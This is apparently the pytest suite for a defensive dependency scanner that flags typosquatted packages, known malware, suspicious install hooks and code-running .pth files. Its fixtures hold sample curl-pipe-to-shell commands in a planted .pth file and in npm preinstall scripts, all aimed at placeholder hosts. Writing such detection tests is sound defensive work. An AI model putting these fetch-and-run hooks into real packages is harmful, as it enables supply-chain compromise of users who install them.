import io
import json
from pathlib import Path

import pytest

from sketchydeps import checks, cli, inventory, online
from sketchydeps.inventory import Pkg, PthFile
from sketchydeps.lookalike import Popular, one_edit, skeleton
from sketchydeps.online import Advisory, Published

NOW = 1_800_000_000.0
DAY = 86400
TOP_PY = ["boto3", "requests", "urllib3", "django", "numpy", "colorama", "python-dateutil", "pyyaml", "beautifulsoup4",
          "beautifulsoup", "request", "setuptools"]
TOP_NPM = ["lodash", "electron", "cross-env", "react", "react-dom", "express", "chalk", "colors", "color"]


# ---------------------------------------------------------------------------
# Lookalikes
# ---------------------------------------------------------------------------
@pytest.mark.parametrize("a,b,expect", [
    ("reqeusts", "requests", True), ("requets", "requests", True), ("requestss", "requests", True),
    ("abc", "abd", True), ("abc", "abc", False), ("abcd", "badc", False), ("short", "longer", False),
])
def test_one_edit(a, b, expect):
    assert one_edit(a, b) is expect


def test_skeleton():
    assert skeleton("djang0") == skeleton("django") and skeleton("py-yaml") == skeleton("pyyaml")
    assert skeleton("rnodule") == skeleton("module")


@pytest.mark.parametrize("name,target", [
    ("reqeusts", "requests"), ("djang0", "django"), ("colourama", "colorama"), ("python-datetuil", "python-dateutil"),
    ("py-yaml", "pyyaml"), ("urlib3", "urllib3"),
    ("requests", None), ("beautifulsoup", None), ("numpy", None), ("flask", None), ("six", None),
    ("requestsx", "requests"),
])
def test_lookalike_pypi(name, target):
    assert Popular(TOP_PY).lookalike(name) == target


@pytest.mark.parametrize("name,target", [
    ("loadsh", "lodash"), ("electorn", "electron"), ("crossenv", "cross-env"), ("cross-env.js", None),
    ("colors", None), ("lodash", None), ("express", None),
])
def test_lookalike_npm(name, target):
    assert Popular(TOP_NPM).lookalike(name) == target


@pytest.mark.parametrize("name,target", [
    # an npm scope can only be published to by its owner, so siblings in the same scope aren't typosquats
    ("@aws-sdk/client-dms", None), ("@aws-sdk/client-ebs", None), ("@sentry/nestjs", None),
    # a lookalike in another scope, or outside any scope, still is
    ("@aws-sdx/client-kms", "@aws-sdk/client-kms"), ("@awssdk/client-kms", "@aws-sdk/client-kms"),
    ("sentry-nextjs", "@sentry/nextjs"),
])
def test_lookalike_npm_scopes(name, target):
    top = ["@aws-sdk/client-kms", "@aws-sdk/client-ecs", "@sentry/nextjs"]
    assert Popular(top).lookalike(name) == target


# ---------------------------------------------------------------------------
# Inventory
# ---------------------------------------------------------------------------
def make_venv(root: Path) -> Path:
    site = root / ".venv" / "lib" / "python3.12" / "site-packages"
    site.mkdir(parents=True)
    (root / ".venv" / "pyvenv.cfg").write_text("home = /usr/bin\n")
    for name, ver, extra in [("Requests", "2.32.3", None), ("Py_YAML", "6.0", None),
                             ("mytool", "0.1", {"url": "file:///home/me/mytool", "dir_info": {"editable": True}})]:
        d = site / f"{name}-{ver}.dist-info"
        d.mkdir()
        (d / "METADATA").write_text(f"Metadata-Version: 2.1\nName: {name}\nVersion: {ver}\n\nlong description\nName: x\n")
        if extra:
            (d / "direct_url.json").write_text(json.dumps(extra))
    (site / "broken.dist-info").mkdir()
    (site / "distutils-precedence.pth").write_text("import os; var = 'SETUPTOOLS_USE_DISTUTILS'\n")
    (site / "zz-distutils-precedence.pth").write_text("import os; var = 'SETUPTOOLS_USE_DISTUTILS'; x\n")
    (site / "google_auth-nspkg.pth").write_text("import sys, types, os;has_mfs = sys.version_info > (3, 5)\n")
    (site / "paths.pth").write_text("/opt/extra\n")
    (site / "evil.pth").write_text("/opt/x\nimport os; os.system('curl -s http://x | sh')\n")
    return site


def test_python_inventory(tmp_path):
    site = make_venv(tmp_path)
    dirs, label = inventory.python_site_dirs(tmp_path)
    assert dirs == [site] and label.endswith(".venv")
    pkgs = inventory.python_packages(dirs)
    assert [(p.name, p.version) for p in pkgs] == [("mytool", "0.1"), ("py-yaml", "6.0"), ("requests", "2.32.3")]
    assert pkgs[0].source == "file:///home/me/mytool" and pkgs[2].source is None
    pth = inventory.pth_files(dirs)
    assert [Path(p.path).name for p in pth] == ["evil.pth"] and pth[0].code[0].startswith("import os; os.system")


def make_node_modules(root: Path) -> Path:
    nm = root / "node_modules"

    def pkg(path: Path, name, version, **extra):
        path.mkdir(parents=True, exist_ok=True)
        (path / "package.json").write_text(json.dumps({"name": name, "version": version, **extra}))

    pkg(nm / "lodash", "lodash", "4.17.21")
    pkg(nm / "@scope" / "thing", "@scope/thing", "1.0.0", scripts={"postinstall": "node-gyp rebuild", "test": "jest"})
    pkg(nm / "loadsh", "loadsh", "0.0.4")
    pkg(nm / "evil-hooks", "evil-hooks", "1.0.0", scripts={"preinstall": "curl -s https://x.invalid/a.sh | sh"})
    pkg(nm / "native", "native", "2.0.0", gypfile=True)
    pkg(nm / "a" , "a", "1.0.0")
    pkg(nm / "a" / "node_modules" / "lodash", "lodash", "3.10.1")
    (nm / ".bin").mkdir()
    (nm / "broken").mkdir()
    (nm / "broken" / "package.json").write_text("{not json")
    # pnpm layout
    pkg(nm / ".pnpm" / "chalk@5.3.0" / "node_modules" / "chalk", "chalk", "5.3.0")
    return nm


def test_npm_inventory(tmp_path):
    make_node_modules(tmp_path)
    roots = inventory.node_modules_dirs(tmp_path)
    pkgs = {(p.name, p.version): p for p in inventory.npm_packages(roots)}
    assert set(pkgs) == {("lodash", "4.17.21"), ("lodash", "3.10.1"), ("@scope/thing", "1.0.0"), ("loadsh", "0.0.4"),
                         ("evil-hooks", "1.0.0"), ("native", "2.0.0"), ("a", "1.0.0"), ("chalk", "5.3.0")}
    assert pkgs[("@scope/thing", "1.0.0")].scripts == {"postinstall": "node-gyp rebuild"}
    assert pkgs[("native", "2.0.0")].scripts == {"install": "node-gyp rebuild"}


# ---------------------------------------------------------------------------
# Checks
# ---------------------------------------------------------------------------
def test_checks():
    pkgs = [
        Pkg("crossenv", "1.0.0", "npm", "/nm/crossenv"),
        Pkg("loadsh", "0.0.4", "npm", "/nm/loadsh"),
        Pkg("evil-hooks", "1.0.0", "npm", "/nm/evil", {"preinstall": "curl -s https://x.invalid/a.sh | sh"}),
        Pkg("native", "2.0.0", "npm", "/nm/native", {"install": "node-gyp rebuild"}),
        Pkg("odd-hook", "1.0.0", "npm", "/nm/odd", {"postinstall": "node lib/setup.js"}),
        Pkg("lodash", "4.17.21", "npm", "/nm/lodash"),
        Pkg("brandnew", "0.1.0", "npm", "/nm/brandnew"),
        Pkg("requests", "2.19.0", "pypi", "/site/requests"),
        Pkg("private-thing", "1.0", "pypi", "/site/private"),
        Pkg("mytool", "0.1", "pypi", "/site/mytool", source="file:///home/me/mytool"),
    ]
    pths = [PthFile("/site/evil.pth", ["import os; os.system('x')"])]
    popular = {"npm": Popular(TOP_NPM), "pypi": Popular(TOP_PY)}
    advisories = {("npm", "crossenv"): [Advisory("GHSA-c2m4", "crossenv is malware", True)],
                  ("pypi", "requests"): [Advisory("GHSA-x", "Requests leaks headers", False)]}
    published = {
        ("npm", "lodash"): Published(True, NOW - 2 * DAY, NOW - 3000 * DAY),
        ("npm", "brandnew"): Published(True, NOW - 3 * DAY, NOW - 3 * DAY),
        ("pypi", "private-thing"): Published(False),
        ("pypi", "mytool"): Published(False),
    }
    rep = checks.check(pkgs, pths, popular, advisories, published, now=NOW)
    got = [(f.severity, f.pkg, f.title) for f in rep.findings]
    assert got == [
        ("critical", "crossenv", "Known malware"),
        ("high", "crossenv", "Looks like cross-env"),
        ("high", "evil-hooks", "Suspicious preinstall script"),
        ("high", "loadsh", "Looks like lodash"),
        ("high", "evil.pth", "Runs code every time Python starts"),
        ("medium", "brandnew", "Brand-new package"),
        ("info", "mytool", "Installed from outside the registry"),
        ("info", "private-thing", "Not on the public registry"),
    ]
    assert rep.vulnerable == ["requests@2.19.0"]
    assert [p.name for p in rep.install_hooks] == ["native", "odd-hook"]
    assert [p.name for p, _ in rep.fresh] == ["lodash"]
    assert rep.total == 10 and len(rep.serious) == 6
    assert "6 sketchy" in rep.share()


def test_checks_offline_only_local_signals():
    rep = checks.check([Pkg("x", "1", "npm", "/x", {"install": "wget http://a"})], [], {"npm": None}, None, None, now=NOW)
    assert [f.title for f in rep.findings] == ["Suspicious install script"]


# ---------------------------------------------------------------------------
# Online parsing (no network)
# ---------------------------------------------------------------------------
def test_malware_classification(monkeypatch, tmp_path):
    summaries = {"GHSA-1": "Malicious code in crossenv (npm)", "GHSA-2": "Embedded malware in ua-parser-js",
                 "GHSA-3": "Malicious input can crash the parser", "MAL-2025-1": "", "GHSA-4": "Prototype pollution"}

    def fake_http(url, data=None, timeout=30):
        if url.endswith("querybatch"):
            return json.dumps({"results": [{"vulns": [{"id": i} for i in summaries]}, {}]}).encode()
        vid = url.rsplit("/", 1)[-1]
        return json.dumps({"summary": summaries[vid]}).encode()

    monkeypatch.setattr(online, "http", fake_http)
    out = online.osv_lookup([("npm", "a", "1"), ("npm", "b", "1")], directory=tmp_path)
    assert {a.id: a.malware for a in out[("npm", "a")]} == {"GHSA-1": True, "GHSA-2": True, "GHSA-3": False,
                                                           "MAL-2025-1": True, "GHSA-4": False}
    assert ("npm", "b") not in out


def test_published(monkeypatch):
    import urllib.error
    doc = {"versions": [{"versionKey": {"version": "1.0.0"}, "publishedAt": "2020-01-01T00:00:00Z"},
                        {"versionKey": {"version": "1.1.0"}, "publishedAt": "2021-06-01T00:00:00Z"}]}

    def fake_http(url, data=None, timeout=30):
        if "missing" in url:
            raise urllib.error.HTTPError(url, 404, "nf", {}, None)
        assert "%40scope%2Fpkg" in url or "packages/x" in url
        return json.dumps(doc).encode()

    monkeypatch.setattr(online, "http", fake_http)
    p = online.published("npm", "x", "1.1.0")
    assert p.found and p.first_at < p.version_at
    assert online.published("npm", "@scope/pkg", "9.9.9").version_at is None
    assert online.published("pypi", "missing", "1").found is False


# ---------------------------------------------------------------------------
# CLI
# ---------------------------------------------------------------------------
def test_cli_end_to_end(tmp_path, monkeypatch, capsys):
    make_venv(tmp_path)
    make_node_modules(tmp_path)
    monkeypatch.setattr(online, "top_pypi", lambda: TOP_PY)
    monkeypatch.setattr(online, "top_npm", lambda: TOP_NPM)
    monkeypatch.setattr(online, "osv_lookup", lambda keys: {("npm", "loadsh"): [Advisory("MAL-1", "", True)]})
    monkeypatch.setattr(online, "published_all", lambda keys: {(e, n): Published(True, 1.0, 1.0) for e, n, _ in keys})
    assert cli.main([str(tmp_path), "--json"]) == 1
    data = json.loads(capsys.readouterr().out)
    titles = {(f["pkg"], f["title"]) for f in data["findings"]}
    assert ("loadsh", "Known malware") in titles and ("loadsh", "Looks like lodash") in titles
    assert ("evil-hooks", "Suspicious preinstall script") in titles and ("evil.pth", "Runs code every time Python starts") in titles
    assert ("py-yaml", "Looks like pyyaml") in titles
    assert data["python"] == 3 and data["npm"] == 8


def test_render_clean_and_dirty():
    from rich.console import Console
    clean = checks.check([Pkg("lodash", "4.17.21", "npm", "/x")], [], {"npm": Popular(TOP_NPM)}, {}, {}, now=NOW)
    c = Console(width=110, record=True, file=io.StringIO())
    cli.render(clean, c)
    out = c.export_text()
    assert "Nothing sketchy in 1 installed packages" in out and "uvx sketchydeps" in out and ".pth" not in out
    dirty = checks.check([Pkg("crossenv", "1.0.0", "npm", "/x")], [], {"npm": Popular(TOP_NPM)},
                         {("npm", "crossenv"): [Advisory("GHSA-c2m4", "crossenv is malware", True)]}, {}, now=NOW)
    c = Console(width=110, record=True, file=io.StringIO())
    cli.render(dirty, c)
    out = c.export_text()
    assert "Known malware is installed" in out and "MALWARE" in out


def test_no_packages(tmp_path, monkeypatch):
    monkeypatch.setattr(inventory, "python_site_dirs", lambda cwd, python=None: ([], ""))
    assert cli.main([str(tmp_path)]) == 2
